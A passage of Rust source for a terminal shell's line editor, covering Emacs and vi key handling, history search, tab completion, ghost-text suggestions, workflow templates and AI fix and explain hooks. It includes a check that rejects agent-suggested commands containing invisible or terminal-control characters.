                out.execute(Clear(ClearType::All))?;
                out.execute(cursor::MoveTo(0, 0))?;
                self.last_rendered_lines = 0;
                self.last_cursor_row = 0;
            }
            (KeyCode::Char('a'), KeyModifiers::CONTROL) => {
                self.cursor = self.last_line_start();
            }
            (KeyCode::Char('e'), KeyModifiers::CONTROL) => {
                // End of current line (not buffer)
                self.cursor = self.current_line_end();
            }
            (KeyCode::Char('k'), KeyModifiers::CONTROL) => {
                let mut end = self.current_line_end();
                // Preserve the complete line break if pasted text has CRLF.
                if end < self.buffer.len()
                    && end > self.cursor
                    && self.buffer.as_bytes()[end - 1] == b'\r'
                {
                    end -= 1;
                }
                self.kill_to(end, consecutive);
            }
            (KeyCode::Char('u'), KeyModifiers::CONTROL) => {
                self.kill_to(self.last_line_start(), consecutive);
            }
            (KeyCode::Char('w'), KeyModifiers::CONTROL)
            | (KeyCode::Backspace, KeyModifiers::ALT) => {
                self.kill_to(self.prev_word_boundary(), consecutive);
            }
            (KeyCode::Char('d'), KeyModifiers::ALT) => {
                self.kill_to(self.forward_word_end(), consecutive);
            }
            (KeyCode::Char('y'), KeyModifiers::CONTROL) => {
                self.yank(false);
            }
            (KeyCode::Char('r'), KeyModifiers::CONTROL) => {
                self.search_mode = Some(SearchMode::open(history));
            }
            (KeyCode::Char('f'), KeyModifiers::CONTROL) => {
                // Keep AI fix after a failed command. Otherwise Ctrl-F is
                // forward-char and cannot silently accept a suggestion.
                if self.ai_worker.is_some() && self.last_error_info.is_some() {
                    self.trigger_ai_fix(state, history);
                } else {
                    self.move_right();
                }
            }
            (KeyCode::Char('\\'), KeyModifiers::ALT) => self.delete_horizontal_space(),
            (KeyCode::Char('t'), KeyModifiers::CONTROL) => self.transpose_graphemes(),
            (KeyCode::Char('t'), KeyModifiers::ALT) => self.transpose_words(),
            (KeyCode::Char('u'), KeyModifiers::ALT) => self.change_word_case(WordCase::Upper),
            (KeyCode::Char('l'), KeyModifiers::ALT) => self.change_word_case(WordCase::Lower),
            (KeyCode::Char('c'), KeyModifiers::ALT) => self.change_word_case(WordCase::Capitalize),
            (KeyCode::Char('.'), KeyModifiers::ALT) => self.recall_argument(history),
            (KeyCode::Char('e'), KeyModifiers::ALT) => {
                // AI explain: explain the current buffer command
                if !self.buffer.is_empty() {
                    self.trigger_ai_explain(state, history);
                }
            }
            (KeyCode::Tab, _) => {
                self.handle_tab(state, history);
            }
            (KeyCode::BackTab, _) => {
                self.step_completion_menu(-1);
            }
            // Take one word of the ghost rather than all of it. A suggestion
            // is often right at the start and wrong at the end — the command
            // and its subcommand, then a path from another directory — and
            // this is how you keep the part that fits.
            (KeyCode::Right, KeyModifiers::CONTROL) | (KeyCode::Char('f'), KeyModifiers::ALT)
                if self.cursor >= self.buffer.len() && self.suggestion.is_some() =>
            {
                self.accept_suggestion_word();
            }
            (KeyCode::Right, KeyModifiers::NONE) => {
                if self.cursor >= self.buffer.len() {
                    if let Some(suggestion) = self.suggestion.take() {
                        self.buffer.push_str(&suggestion);
                        self.cursor = self.buffer.len();
                    }
                } else {
                    self.move_right();
                }
            }
            (KeyCode::Char('b'), KeyModifiers::CONTROL) | (KeyCode::Left, KeyModifiers::NONE) => {
                self.move_left();
            }
            (KeyCode::Home, _) => {
                self.cursor = self.last_line_start();
            }
            (KeyCode::End, _) => {
                self.cursor = self.current_line_end();
            }
            // While the completion menu is open the arrows belong to it.
            // Walking away into history would discard a menu the person is
            // still reading, and there is no way back to it.
            (KeyCode::Up, _) | (KeyCode::Char('p'), KeyModifiers::CONTROL)
                if self.completion_menu.is_some() =>
            {
                self.step_completion_menu(-1);
            }
            (KeyCode::Down, _) | (KeyCode::Char('n'), KeyModifiers::CONTROL)
                if self.completion_menu.is_some() =>
            {
                self.step_completion_menu(1);
            }
            // Readline history keys navigate whole entries even when an
            // arrow would still move within a multiline draft.
            (KeyCode::Char('p'), KeyModifiers::CONTROL) | (KeyCode::PageUp, KeyModifiers::NONE) => {
                self.previous_history(history)
            }
            (KeyCode::Char('n'), KeyModifiers::CONTROL)
            | (KeyCode::PageDown, KeyModifiers::NONE) => self.next_history(history),
            (KeyCode::Up, _) => {
                // Multiline: move cursor up within buffer if not on first line
                let before_cursor = &self.buffer[..self.cursor];
                if before_cursor.contains('\n') {
                    self.move_cursor_up();
                } else {
                    // First line — navigate history
                    self.previous_history(history);
                }
            }
            (KeyCode::Down, _) => {
                // Multiline: move cursor down within buffer if not on last line
                let after_cursor = &self.buffer[self.cursor..];
                if after_cursor.contains('\n') {
                    self.move_cursor_down();
                } else {
                    self.next_history(history);
                }
            }
            (KeyCode::Backspace, _) => {
                if self.cursor > 0 {
                    self.delete_previous_grapheme();
                }
            }
            (KeyCode::Delete, _) => {
                self.delete_char();
            }
            (KeyCode::Right, KeyModifiers::ALT) | (KeyCode::Right, KeyModifiers::CONTROL) => {
                // Accept one word from ghost text suggestion (fish-style partial accept)
                if self.cursor >= self.buffer.len() {
                    if let Some(ref suggestion) = self.suggestion {
                        let word_end = find_next_word_boundary(suggestion);
                        self.accept_suggestion_prefix(word_end);
                    }
                } else {
                    // Move cursor forward by one word when not at end
                    let new_pos = self.next_word_boundary();
                    self.cursor = new_pos;
                }
            }
            (KeyCode::Char('f'), KeyModifiers::ALT) => self.cursor = self.forward_word_end(),
            (KeyCode::Char('b'), KeyModifiers::ALT)
            | (KeyCode::Left, KeyModifiers::ALT)
            | (KeyCode::Left, KeyModifiers::CONTROL) => {
                // Move cursor backward by one word
                let new_pos = self.prev_word_boundary();
                self.cursor = new_pos;
            }
            (KeyCode::Char(c), KeyModifiers::NONE | KeyModifiers::SHIFT)
                if !crate::terminal_text::is_terminal_ambiguous(c) =>
            {
                self.buffer.insert(self.cursor, c);
                self.cursor += c.len_utf8();
            }
            _ => {}
        }

        Ok(KeyAction::Continue)
    }

    fn handle_vi_key(
        &mut self,
        key: KeyEvent,
        state: &mut ShellState,
        history: &mut History,
    ) -> io::Result<KeyAction> {
        let action = match self.vi_mode {
            ViMode::Insert => self.handle_vi_insert_key(key, state, history),
            ViMode::Normal => self.handle_vi_normal_key(key, state, history),
        }?;
        if self.vi_mode == ViMode::Normal {
            self.clamp_vi_normal_cursor();
        }
        Ok(action)
    }

    fn handle_vi_insert_key(
        &mut self,
        key: KeyEvent,
        state: &mut ShellState,
        history: &mut History,
    ) -> io::Result<KeyAction> {
        match (key.code, key.modifiers) {
            (KeyCode::Esc, _) => {
                self.last_was_kill = false;
                self.vi_mode = ViMode::Normal;
                // Move cursor back one if possible (vi behavior)
                if !self.at_line_start() {
                    self.move_left();
                }
                // Set block cursor
                print!("\x1b[1 q");
            }
            // In insert mode, most keys behave like Emacs mode
            _ => return self.handle_emacs_key(key, state, history),
        }
        Ok(KeyAction::Continue)
    }

    fn handle_vi_normal_key(
        &mut self,
        key: KeyEvent,
        state: &mut ShellState,
        history: &mut History,
    ) -> io::Result<KeyAction> {
        // Handle pending multi-char commands (dd, dw, etc.)
        if let Some(pending) = self.vi_pending.take() {
            return self.handle_vi_pending(pending, key);
        }

        match (key.code, key.modifiers) {
            // Mode switching
            (KeyCode::Char('i'), KeyModifiers::NONE) => {
                self.vi_mode = ViMode::Insert;
                print!("\x1b[5 q"); // line cursor
            }
            (KeyCode::Char('a'), KeyModifiers::NONE) => {
                self.vi_mode = ViMode::Insert;
                if !self.at_line_end() {
                    self.move_right();
                }
                print!("\x1b[5 q");
            }
            (KeyCode::Char('A'), KeyModifiers::SHIFT) => {
                self.vi_mode = ViMode::Insert;
                self.cursor = self.current_line_end();
                print!("\x1b[5 q");
            }
            (KeyCode::Char('I'), KeyModifiers::SHIFT) => {
                self.vi_mode = ViMode::Insert;
                self.cursor = self.last_line_start();
                print!("\x1b[5 q");
            }
            (KeyCode::Char('o'), KeyModifiers::NONE) => {
                self.vi_mode = ViMode::Insert;
                self.cursor = self.current_line_end();
                self.buffer.insert(self.cursor, '\n');
                self.cursor += 1;
                print!("\x1b[5 q");
            }
            (KeyCode::Char('O'), KeyModifiers::SHIFT) => {
                self.vi_mode = ViMode::Insert;
                let start = self.last_line_start();
                self.buffer.insert(start, '\n');
                self.cursor = start;
                print!("\x1b[5 q");
            }

            // Movement
            (KeyCode::Char('h'), KeyModifiers::NONE) | (KeyCode::Left, _) => {
                if !self.at_line_start() {
                    self.move_left();
                }
            }
            (KeyCode::Char('l'), KeyModifiers::NONE) | (KeyCode::Right, _) => {
                if !self.at_line_end() {
                    self.move_right();
                }
            }
            (KeyCode::Char('j'), KeyModifiers::NONE) | (KeyCode::Down, _) => {
                let after_cursor = &self.buffer[self.cursor..];
                if after_cursor.contains('\n') {
                    self.move_cursor_down();
                } else {
                    self.next_history(history);
                }
            }
            (KeyCode::Char('k'), KeyModifiers::NONE) | (KeyCode::Up, _) => {
                let before_cursor = &self.buffer[..self.cursor];
                if before_cursor.contains('\n') {
                    self.move_cursor_up();
                } else {
                    self.previous_history(history);
                }
            }
            (KeyCode::Char('0'), KeyModifiers::NONE) => {
                self.cursor = self.last_line_start();
            }
            (KeyCode::Char('$'), KeyModifiers::SHIFT) | (KeyCode::End, _) => {
                self.cursor = self.current_line_end();
                // In normal mode, cursor sits ON the last char, not past it
                let end = self.current_line_end();
                if end > self.last_line_start() {
                    self.cursor = self.prev_grapheme_boundary_from(end);
                }
            }
            (KeyCode::Char('^'), KeyModifiers::SHIFT) | (KeyCode::Home, _) => {
                // Go to first non-whitespace char
                let start = self.last_line_start();
                let end = self.current_line_end();
                let line = &self.buffer[start..end];
                let indent = line.len() - line.trim_start().len();
                self.cursor = start + indent;
            }

            // Word movement
            (KeyCode::Char('w'), KeyModifiers::NONE) => {
                self.vi_word_forward();
            }
            (KeyCode::Char('b'), KeyModifiers::NONE) => {
                self.vi_word_backward();
            }
            (KeyCode::Char('e'), KeyModifiers::NONE) => {
                self.vi_word_end();
            }

            // Editing
            (KeyCode::Char('x'), KeyModifiers::NONE) => {
                if !self.at_line_end() {
                    self.delete_char();
                }
            }
            (KeyCode::Char('X'), KeyModifiers::SHIFT) => {
                if !self.at_line_start() {
                    self.delete_previous_grapheme();
                }
            }
            (KeyCode::Char('d'), KeyModifiers::NONE) => {
                self.vi_pending = Some('d');
            }
            (KeyCode::Char('c'), KeyModifiers::NONE) => {
                self.vi_pending = Some('c');
            }
            (KeyCode::Char('C'), KeyModifiers::SHIFT) => {
                // Change to end of line
                let end = self.current_line_end();
                self.delete_grapheme_range(self.cursor, end);
                self.vi_mode = ViMode::Insert;
                print!("\x1b[5 q");
            }
            (KeyCode::Char('D'), KeyModifiers::SHIFT) => {
                // Delete to end of line
                let end = self.current_line_end();
                self.delete_grapheme_range(self.cursor, end);
            }
            (KeyCode::Char('s'), KeyModifiers::NONE) => {
                // Substitute char
                if !self.at_line_end() {
                    self.delete_char();
                }
                self.vi_mode = ViMode::Insert;
                print!("\x1b[5 q");
            }
            (KeyCode::Char('S'), KeyModifiers::SHIFT) => {
                // Substitute line
                let start = self.last_line_start();
                let end = self.current_line_end();
                self.buffer.drain(start..end);
                self.cursor = start;
                self.vi_mode = ViMode::Insert;
                print!("\x1b[5 q");
            }
            (KeyCode::Char('r'), KeyModifiers::NONE) => {
                self.vi_pending = Some('r');
            }
            (KeyCode::Char('p'), KeyModifiers::NONE) => {
                // Paste - not implemented (no clipboard)
            }

            // Search
            (KeyCode::Char('/'), KeyModifiers::NONE) => {
                self.search_mode = Some(SearchMode::open(history));
            }

            // Enter submits in normal mode
            (KeyCode::Enter, _) => return Ok(self.handle_enter(state, history, false)),

            // Ctrl+C interrupt
            (KeyCode::Char('c'), KeyModifiers::CONTROL) => {
                return Ok(KeyAction::Interrupt);
            }
            (KeyCode::Char('d'), KeyModifiers::CONTROL) => {
                return Ok(KeyAction::Eof);
            }
            (KeyCode::Char('l'), KeyModifiers::CONTROL) => {
                let mut out = stdout();
                out.execute(Clear(ClearType::All))?;
                out.execute(cursor::MoveTo(0, 0))?;
                self.last_rendered_lines = 0;
                self.last_cursor_row = 0;
            }

            _ => {}
        }
        Ok(KeyAction::Continue)
    }

    fn handle_vi_pending(&mut self, pending: char, key: KeyEvent) -> io::Result<KeyAction> {
        match pending {
            'd' => {
                match key.code {
                    KeyCode::Char('d') => {
                        // dd: delete entire line
                        let start = self.last_line_start();
                        let end = self.current_line_end();
                        // Also delete the newline if there is one
                        if end < self.buffer.len() && self.buffer.as_bytes()[end] == b'\n' {
                            self.buffer.drain(start..end + 1);
                            self.cursor = start.min(self.buffer.len().saturating_sub(1));
                        } else if start > 0 {
                            // Delete preceding newline instead
                            let new_start = start - 1;
                            self.buffer.drain(new_start..end);
                            self.cursor = new_start.min(self.buffer.len());
                        } else {
                            self.buffer.drain(start..end);
                            self.cursor = start.min(self.buffer.len().saturating_sub(1));
                        }
                    }
                    KeyCode::Char('w') => {
                        // dw: delete word
                        let start = self.cursor;
                        self.vi_word_forward();
                        self.delete_grapheme_range(start, self.cursor);
                    }
                    KeyCode::Char('$') => {
                        // d$: delete to end of line
                        let end = self.current_line_end();
                        self.delete_grapheme_range(self.cursor, end);
                    }
                    KeyCode::Char('0') => {
                        // d0: delete to start of line
                        let start = self.last_line_start();
                        self.delete_grapheme_range(start, self.cursor);
                    }
                    _ => {}
                }
            }
            'c' => {
                match key.code {
                    KeyCode::Char('c') => {
                        // cc: change entire line
                        let start = self.last_line_start();
                        let end = self.current_line_end();
                        self.buffer.drain(start..end);
                        self.cursor = start;
                        self.vi_mode = ViMode::Insert;
                        print!("\x1b[5 q");
                    }
                    KeyCode::Char('w') => {
                        // cw: change word
                        let start = self.cursor;
                        self.vi_word_forward();
                        self.delete_grapheme_range(start, self.cursor);
                        self.vi_mode = ViMode::Insert;
                        print!("\x1b[5 q");
                    }
                    _ => {}
                }
            }
            'r' => {
                // Replace single character
                if let KeyCode::Char(c) = key.code {
                    if !self.at_line_end() && !crate::terminal_text::is_terminal_ambiguous(c) {
                        // Replace the display character atomically, including
                        // a cluster joined around the caret by an earlier edit.
                        let start = self.grapheme_start_at_cursor();
                        let end = self.next_grapheme_boundary();
                        self.buffer.replace_range(start..end, &c.to_string());
                        self.cursor = start;
                        self.cursor = self.grapheme_start_at_cursor();
                    }
                }
            }
            _ => {}
        }
        Ok(KeyAction::Continue)
    }

    // Browsing search results must never change the editable draft. Enter
    // accepts the visible result for further editing, without submitting it.
    fn handle_search_key(&mut self, key: KeyEvent, history: &History) -> io::Result<KeyAction> {
        let search = self.search_mode.as_mut().unwrap();
        let count = search.rich_results.len();
        let page = SearchMode::page_size(self.terminal_width, self.terminal_height);
        if let Some(target) = page_selection(key.code, search.selected, count, page) {
            search.selected = target;
            return Ok(KeyAction::Continue);
        }
        match (key.code, key.modifiers) {
            (KeyCode::Enter, _) => {
                // A resize can hide all results. Never accept an invisible row.
                if let Some((result, _, _, _)) = search
                    .rich_results
                    .get(search.selected)
                    .filter(|_| page > 0)
                {
                    self.buffer.clone_from(result);
                    self.cursor = self.buffer.len();
                    if self.vi_mode == ViMode::Normal {
                        self.clamp_vi_normal_cursor();
                    }
                }
                self.search_mode = None;
            }
            (KeyCode::Up, _) | (KeyCode::Char('p'), KeyModifiers::CONTROL) => {
                search.selected = search.selected.saturating_sub(1);
            }
            (KeyCode::Down, _) | (KeyCode::Char('n'), KeyModifiers::CONTROL) => {
                search.selected = (search.selected + 1).min(count.saturating_sub(1));
            }
            (KeyCode::Left, _) | (KeyCode::Char('b'), KeyModifiers::CONTROL) => {
                search.cursor = search.left();
            }
            (KeyCode::Right, _) | (KeyCode::Char('f'), KeyModifiers::CONTROL) => {
                search.cursor = search.right();
            }
            (KeyCode::Char('a'), KeyModifiers::CONTROL) => search.cursor = 0,
            (KeyCode::Char('e'), KeyModifiers::CONTROL) => search.cursor = search.query.len(),
            (KeyCode::Delete, _) | (KeyCode::Char('d'), KeyModifiers::CONTROL) => {
                search.replace(search.cursor..search.right(), "", history);
            }
            (KeyCode::Char('k'), KeyModifiers::CONTROL) => {
                search.replace(search.cursor..search.query.len(), "", history);
            }
            (KeyCode::Char('u'), KeyModifiers::CONTROL) => {
                search.replace(0..search.query.len(), "", history);
            }
            (KeyCode::Char('w'), KeyModifiers::CONTROL)
            | (KeyCode::Backspace, KeyModifiers::ALT) => {
                let start = Self::previous_word_start(&search.query[..search.cursor]);
                search.replace(start..search.cursor, "", history);
            }
            (KeyCode::Char('r'), KeyModifiers::CONTROL) => {
                if count > 0 {
                    search.selected = (search.selected + 1) % count;
                }
            }
            (KeyCode::Backspace, _) => {
                search.replace(search.left()..search.cursor, "", history);
            }
            (KeyCode::Char(c), KeyModifiers::NONE | KeyModifiers::SHIFT) => {
                search.paste(c.encode_utf8(&mut [0; 4]), history);
            }
            _ => self.search_mode = None,
        }
        Ok(KeyAction::Continue)
    }

    fn handle_workflow_key(&mut self, key: KeyEvent, state: &ShellState) -> io::Result<KeyAction> {
        if key.code == KeyCode::Esc {
            self.cancel_workflow();
            return Ok(KeyAction::Continue);
        }
        if key.modifiers.contains(KeyModifiers::CONTROL) {
            match key.code {
                KeyCode::Char('c') => {
                    self.cancel_workflow();
                    return Ok(KeyAction::Interrupt);
                }
                KeyCode::Char('d') => {
                    self.cancel_workflow();
                    return Ok(KeyAction::Eof);
                }
                _ => {}
            }
        }

        let filling_parameters = self
            .workflow_mode
            .as_ref()
            .is_some_and(|mode| mode.session.is_some());
        if filling_parameters {
            self.handle_workflow_parameter_key(key);
        } else {
            self.handle_workflow_search_key(key, state);
        }
        Ok(KeyAction::Continue)
    }

    fn handle_workflow_search_key(&mut self, key: KeyEvent, state: &ShellState) {
        match key.code {
            KeyCode::Enter => {
                let selected = self
                    .workflow_mode
                    .as_ref()
                    .and_then(|mode| mode.results.get(mode.selected).cloned());
                let Some(workflow) = selected else {
                    return;
                };
                match workflows::WorkflowSession::new(workflow) {
                    Ok(session) if session.is_complete() => match session.render() {
                        Ok(command) => self.finish_workflow(command),
                        Err(error) => self.ai_error = Some(format!("Workflow error: {error}")),
                    },
                    Ok(session) => {
                        if let Some(mode) = self.workflow_mode.as_mut() {
                            mode.session = Some(session);
                            mode.suggestion_selected = None;
                        }
                    }
                    Err(error) => self.ai_error = Some(format!("Workflow error: {error}")),
                }
            }
            KeyCode::Up => {
                if let Some(mode) = self.workflow_mode.as_mut() {
                    mode.selected = mode.selected.saturating_sub(1);
                }
            }
            KeyCode::Down => {
                if let Some(mode) = self.workflow_mode.as_mut() {
                    if !mode.results.is_empty() {
                        mode.selected = (mode.selected + 1).min(mode.results.len() - 1);
                    }
                }
            }
            KeyCode::Backspace => {
                if let Some(mode) = self.workflow_mode.as_mut() {
                    pop_grapheme(&mut mode.query);
                    mode.results = state
                        .workflow_registry
                        .search(&mode.query)
                        .into_iter()
                        .cloned()
                        .collect();
                    mode.selected = 0;
                }
            }
            KeyCode::Char(character)
                if key.modifiers == KeyModifiers::NONE || key.modifiers == KeyModifiers::SHIFT =>
            {
                if crate::terminal_text::is_terminal_ambiguous(character) {
                    return;
                }
                if let Some(mode) = self.workflow_mode.as_mut() {
                    mode.query.push(character);
                    mode.results = state
                        .workflow_registry
                        .search(&mode.query)
                        .into_iter()
                        .cloned()
                        .collect();
                    mode.selected = 0;
                }
            }
            _ => {}
        }
    }

    fn handle_workflow_parameter_key(&mut self, key: KeyEvent) {
        match key.code {
            KeyCode::Enter => {
                let completed_command = self.workflow_mode.as_mut().and_then(|mode| {
                    let session = mode.session.as_mut()?;
                    mode.suggestion_selected = None;
                    if session.current_index() + 1 >= session.parameter_count() {
                        // Rendering can fail (most notably at the bounded
                        // expansion limit).  Validate the completed command
                        // before advancing to the terminal session state so
                        // the user can still edit the final parameter.
                        Some(session.preview())
                    } else {
                        session.advance();
                        None
                    }
                });
                match completed_command {
                    Some(Ok(command)) => self.finish_workflow(command),
                    None => {}
                    Some(Err(error)) => self.ai_error = Some(format!("Workflow error: {error}")),
                }
            }
            KeyCode::Tab | KeyCode::Down => self.step_workflow_suggestion(1),
            KeyCode::BackTab | KeyCode::Up => self.step_workflow_suggestion(-1),
            KeyCode::Backspace => {
                if let Some(mode) = self.workflow_mode.as_mut() {
                    if let Some(session) = mode.session.as_mut() {
                        // The session API pops a scalar at a time.
                        let scalars = session
                            .current_value()
                            .and_then(|value| value.graphemes(true).next_back())
                            .map_or(0, |g| g.chars().count());
                        for _ in 0..scalars {
                            session.pop_current();
                        }
                    }
                    mode.suggestion_selected = None;
                }
            }
            KeyCode::Char(character)
                if key.modifiers == KeyModifiers::NONE || key.modifiers == KeyModifiers::SHIFT =>
            {
                if crate::terminal_text::is_terminal_ambiguous(character) {
                    return;
                }
                if let Some(mode) = self.workflow_mode.as_mut() {
                    let result = mode
                        .session
                        .as_mut()
                        .map(|session| session.push_current(character));
                    mode.suggestion_selected = None;
                    if let Some(Err(error)) = result {
                        self.ai_error = Some(format!("Workflow error: {error}"));
                    }
                }
            }
            _ => {}
        }
    }

    fn handle_workflow_paste(&mut self, text: &str, state: &ShellState) {
        if !crate::terminal_text::is_safe_inline(text) {
            self.ai_error =
                Some("Workflow paste rejected: invisible or terminal-control text".to_string());
            return;
        }
        let Some(mode) = self.workflow_mode.as_mut() else {
            return;
        };
        if let Some(session) = mode.session.as_mut() {
            let value = format!("{}{}", session.current_value().unwrap_or_default(), text);
            if let Err(error) = session.set_current_value(value) {
                self.ai_error = Some(format!("Workflow error: {error}"));
            }
            mode.suggestion_selected = None;
        } else {
            mode.query.push_str(text);
            mode.results = state
                .workflow_registry
                .search(&mode.query)
                .into_iter()
                .cloned()
                .collect();
            mode.selected = 0;
        }
    }

    fn step_workflow_suggestion(&mut self, direction: isize) {
        let Some(mode) = self.workflow_mode.as_mut() else {
            return;
        };
        let Some(session) = mode.session.as_mut() else {
            return;
        };
        let suggestions = session
            .current_placeholder()
            .map(|parameter| parameter.suggestions.clone())
            .unwrap_or_default();
        if suggestions.is_empty() {
            return;
        }

        let next = match mode.suggestion_selected {
            Some(selected) => {
                (selected as isize + direction).rem_euclid(suggestions.len() as isize) as usize
            }
            None if direction < 0 => suggestions.len() - 1,
            None => 0,
        };
        if let Err(error) = session.set_current_value(suggestions[next].clone()) {
            self.ai_error = Some(format!("Workflow error: {error}"));
            return;
        }
        mode.suggestion_selected = Some(next);
    }

    fn open_workflow(&mut self, state: &ShellState) {
        self.last_was_kill = false;
        let results = state.workflow_registry.all().into_iter().cloned().collect();
        self.workflow_mode = Some(WorkflowMode {
            query: String::new(),
            results,
            selected: 0,
            original_input: WorkflowInputSnapshot {
                buffer: self.buffer.clone(),
                cursor: self.cursor,
                suggestion: self.suggestion.clone(),
            },
            session: None,
            suggestion_selected: None,
        });
    }

    fn finish_workflow(&mut self, command: String) {
        self.buffer = command;
        self.cursor = self.buffer.len();
        self.suggestion = None;
        self.workflow_mode = None;
    }

    fn cancel_workflow(&mut self) {
        let Some(mode) = self.workflow_mode.take() else {
            return;
        };
        self.buffer = mode.original_input.buffer;
        self.cursor = mode.original_input.cursor.min(self.buffer.len());
        self.suggestion = mode.original_input.suggestion;
    }

    /// Narrow the open menu by one typed character, or widen it by one
    /// backspace, without re-running completion.
    ///
    /// The menu's candidates were computed for the word as it stood when it
    /// opened; typing filters that same set. When nothing survives, the menu
    /// closes and the keystroke lands as ordinary input — the word has moved
    /// past anything that was on offer.
    fn narrow_completion_menu(&mut self, key: KeyCode) {
        let Some(menu) = self.completion_menu.as_mut() else {
            return;
        };
        match key {
            KeyCode::Char(ch) if !crate::terminal_text::is_terminal_ambiguous(ch) => {
                menu.original_word.push(ch);
            }
            KeyCode::Backspace => {
                if !pop_grapheme(&mut menu.original_word) {
                    self.cancel_completion();
                    return;
                }
            }
            _ => return,
        }

        menu.refilter(key == KeyCode::Backspace);
        if menu.matches.is_empty() {
            self.cancel_completion();
        } else {
            self.step_completion_menu(0);
        }
    }

    /// What separates one accepted piece of a suggestion from the next.
    /// Path separators count, so accepting a long path arrives one directory
    /// at a time rather than all at once.
    fn is_suggestion_gap(ch: char) -> bool {
        ch.is_whitespace() || ch == '/' || ch == '=' || ch == ':'
    }

    /// Append the first word of the ghost suggestion, keeping the rest as a
    /// ghost. A word here is a run of separators plus the text that follows,
    /// so accepting from `" origin main"` gives `" origin"` and leaves
    /// `" main"` — one press, one meaningful piece.
    fn accept_suggestion_word(&mut self) {
        let Some(suggestion) = &self.suggestion else {
            return;
        };
        let end = word_end(suggestion, Self::is_suggestion_gap);
        self.accept_suggestion_prefix(end);
    }

    fn accept_suggestion_prefix(&mut self, end: usize) {
        let Some(suggestion) = &mut self.suggestion else {
            return;
        };
        self.buffer.push_str(&suggestion[..end]);
        self.cursor = self.buffer.len();
        if end == suggestion.len() {
            self.suggestion = None;
        } else {
            suggestion.drain(..end);
        }
    }

    /// Remember a completion that was actually taken, so it leads the list
    /// next time. Recorded on acceptance, never on merely being shown or
    /// cycled past — the point is which candidate was wanted.
    fn record_accepted_completion(&self, word_start: usize, text: &str, state: &ShellState) {
        if let Some(cmd) = completer::command_at(&self.buffer, word_start, state) {
            completer::record_accepted(&cmd, text);
        }
    }

    /// Move the completion menu's selection by `step`, wrapping at both ends,
    /// and put the newly selected candidate in the buffer so the line always
    /// shows what accepting it would give.
    fn step_completion_menu(&mut self, step: isize) {
        let Some(menu) = self.completion_menu.as_mut() else {
            return;
        };
        let count = menu.matches.len();
        if count == 0 {
            return;
        }
        let selected = menu.selected as isize + step;
        menu.selected = selected.rem_euclid(count as isize) as usize;
        let text = &menu.current().unwrap().text;
        self.buffer
            .replace_range(menu.word_start..self.cursor, text);
        self.cursor = menu.word_start + text.len();
    }

    fn handle_tab(&mut self, state: &mut ShellState, history: &History) {
        if self.completion_menu.is_some() {
            self.step_completion_menu(1);
            return;
        }

        let (word_start, completions) =
            completer::complete_with_history(&self.buffer, self.cursor, state, Some(history));

        match completions.len() {
            0 => {}
            1 => {
                let text = &completions[0].text;
                self.record_accepted_completion(word_start, text, state);
                let typed = &self.buffer[word_start..self.cursor];
                let unchanged = if completions[0].is_dir {
                    typed == text
                } else {
                    typed.strip_suffix(' ') == Some(text.as_str())
                };
                if unchanged {
                    return;
                }
                self.record_edit(self.draft());
                self.buffer.replace_range(word_start..self.cursor, text);
                self.cursor = word_start + text.len();
                if !completions[0].is_dir {
                    self.buffer.insert(self.cursor, ' ');
                    self.cursor += 1;
                }
            }
            _ => {
                let common = common_prefix(&completions);
                if common.len() > self.cursor - word_start {
                    self.record_edit(self.draft());
                    self.buffer.replace_range(word_start..self.cursor, &common);
                    self.cursor = word_start + common.len();
                } else {
                    let original_word = self.buffer[word_start..self.cursor].to_string();
                    self.completion_menu = Some(CompletionMenu::new(
                        completions,
                        word_start,
                        original_word,
                        common,
                    ));
                    self.step_completion_menu(0);
                }
            }
        }
    }

    fn build_ai_context(&self, _state: &ShellState, history: &History) -> AiContext {
        let cwd_path = std::env::current_dir().unwrap_or_default();
        let cwd = cwd_path.display().to_string();
        let os = std::env::consts::OS.to_string();
        let recent_history = if self.ai_include_extended_context {
            history
                .entries()
                .iter()
                .rev()
                .take(5)
                .map(|s| s.to_string())
                .collect()
        } else {
            Vec::new()
        };
        let git_status = if self.ai_include_extended_context {
            crate::prompt::bounded_git_stdout(
                &cwd_path,
                &["status", "--short"],
                MAX_AI_GIT_STATUS_PROBE_BYTES,
            )
            .and_then(|output| String::from_utf8(output).ok())
            .filter(|s| !s.is_empty())
        } else {
            None
        };
        let execution_digest = if self.ai_include_extended_context {
            crate::execution::ExecutionJournal::configured().and_then(|journal| {
                crate::execution_context::agent_digest(&journal, 8, None, Some(cwd.as_str())).ok()
            })
        } else {
            None
        };
        AiContext {
            cwd,
            os,
            recent_history,
            git_status,
            last_error: last_error_with_execution_output(
                self.last_error_info.clone(),
                self.last_error_execution_id.as_deref(),
                self.ai_include_extended_context,
                |execution_id| {
                    let journal = crate::execution::ExecutionJournal::configured()?;
                    let record = journal.get(execution_id).ok().flatten()?;
                    record.output.map(|output| output.text)
                },
            ),
            execution_digest,
        }
    }

    fn ai_generation_prompt(&self) -> Option<&str> {
        self.ai_worker.as_ref()?;
        self.buffer
            .strip_prefix("# ")
            .filter(|prompt| !prompt.is_empty())
    }

    fn snapshot_ai_input(&mut self) {
        self.ai_saved_input = Some(AiInputSnapshot {
            buffer: self.buffer.clone(),
            cursor: self.cursor,
            suggestion: self.suggestion.clone(),
        });
        self.ai_error = None;
    }

    fn restore_ai_input(&mut self) {
        if let Some(saved) = self.ai_saved_input.take() {
            self.buffer = saved.buffer;
            self.cursor = saved.cursor.min(self.buffer.len());
            self.suggestion = saved.suggestion;
        }
    }

    /// Move the agent's review-only prefill into the line buffer.
    ///
    /// This is the last boundary before untrusted text becomes an executable
    /// line: the prompt renders the prefill as ordinary typed input and one
    /// Enter runs it, with no `confirm_danger` RUN gate and no second
    /// validation pass. Anything the review card had to escape in order to
    /// display it would therefore be executed in a spelling the user never saw
    /// — exactly the exact-review break `terminal_text` warns about — so it is
    /// dropped and reported instead of inserted. `agent.rs` already refuses to
    /// produce such a prefill; keeping the check here makes the invariant a
    /// property of the seam rather than of its current only producer.
    fn take_editor_prefill(&mut self, state: &mut ShellState) {
        let Some(prefill) = state.pending_editor_insert.take() else {
            return;
        };
        if crate::terminal_text::is_safe_inline(&prefill) {
            self.buffer.push_str(&prefill);
            self.cursor = self.buffer.len();
        } else {
            self.ai_error = Some(
                "Agent insert rejected: invisible or terminal-control text in the command"
                    .to_string(),
            );
        }
    }

    /// End an in-flight request — both the editor's ownership of the reply and
    /// the work itself.
    ///
    /// Dropping the reply alone was the bug: the worker stayed connected to the
    /// provider, billed, and holding the single in-flight slot until its own
    /// 30 s read timeout, so a third `#`/Ctrl-F/Alt-E inside that window was
    /// refused with nothing shown to the user. Cancelling through the request
